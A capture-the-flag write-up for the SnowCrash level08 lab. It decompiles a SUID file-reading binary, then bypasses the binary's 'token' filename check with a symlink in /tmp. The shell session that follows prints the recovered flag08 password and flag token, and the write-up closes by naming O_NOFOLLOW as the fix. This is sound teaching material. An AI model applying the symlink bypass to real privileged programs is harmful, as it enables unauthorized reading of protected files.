Listing the user's home directory, we see a `SUID`'d binary named `level08` owned by `flag08` user, and a file named `token` that is only readable by the `flag08` user

```bash
level08@SnowCrash:~$ ls -lah level08 token
-rwsr-s---+ 1 flag08 level08 8.5K Mar  5  2016 level08
-rw-------  1 flag08 flag08    26 Mar  5  2016 token
```

decompiling the binary, it gives us this:

```c
void sub.dbg.main_8048554(int param_1,uint *param_2)

{
    int iVar1;
    int iVar2;
    int in_GS_OFFSET;
    uchar auStack_414 [1024];
    int iStack_14;
    
    //int main(int argc,char ** argv,char ** envp);
    iStack_14 = *(in_GS_OFFSET + 0x14);
    if (param_1 == 1) {
        sym.imp.printf("%s [file to read]\n",*param_2);
    //WARNING: Subroutine does not return
        sym.imp.exit(1);
    }
    iVar1 = sym.imp.strstr(param_2[1],"token");
    if (iVar1 != 0) {
        sym.imp.printf("You may not access \'%s\'\n",param_2[1]);
    //WARNING: Subroutine does not return
        sym.imp.exit(1);
    }
    iVar1 = sym.imp.open(param_2[1],0);
    if (iVar1 == -1) {
    //WARNING: Subroutine does not return
        sym.imp.err(1,"Unable to open %s",param_2[1]);
    }
    iVar2 = sym.imp.read(iVar1,auStack_414,0x400);
    if (iVar2 == -1) {
    //WARNING: Subroutine does not return
        sym.imp.err(1,"Unable to read fd %d",iVar1);
    }
    sym.imp.write(1,auStack_414,iVar2);
    if (iStack_14 != *(in_GS_OFFSET + 0x14)) {
    //WARNING: Subroutine does not return
        sym.imp.__stack_chk_fail();
    }
    return;
}
```

We can see that the executable gets a filename as an argument and tries to read it, and there is a special filtering going on for restricting read access on any file named `token`.

```bash
level08@SnowCrash:~$ echo hello > /tmp/lol
level08@SnowCrash:~$ ./level08 /tmp/lol
hello
level08@SnowCrash:~$ ./level08 ./token 
You may not access './token'
```

The first thing that popped into my mind is how i can bypass the file name check, and i instantly thought about symbolic links _(not a hardlink)_, as the `open` syscall by default follows _symlinks_.

```bash
level08@SnowCrash:~$ cat /home/user/level08/token
cat: /home/user/level08/token: Permission denied
level08@SnowCrash:~$ ln -s /home/user/level08/token /tmp/nekot
level08@SnowCrash:~$ ls -lah /tmp/nekot
lrwxrwxrwx 1 level08 level08 24 Aug 22 17:51 /tmp/nekot -> /home/user/level08/token
level08@SnowCrash:~$ ./level08 /tmp/nekot
quif5eloekouj29ke0vouxean
level08@SnowCrash:~$ su flag08
Password: 
Don't forget to launch getflag !
flag08@SnowCrash:~$ getflag
Check flag.Here is your token : 25749xKZ8L7DkSCwJkT9dyv6f
```

Search for the `O_NOFOLLOW` flag in the [`open` man page](https://linux.die.net/man/2/open), it is a  flag used for `open` syscall to instruct it to not follow symlinks.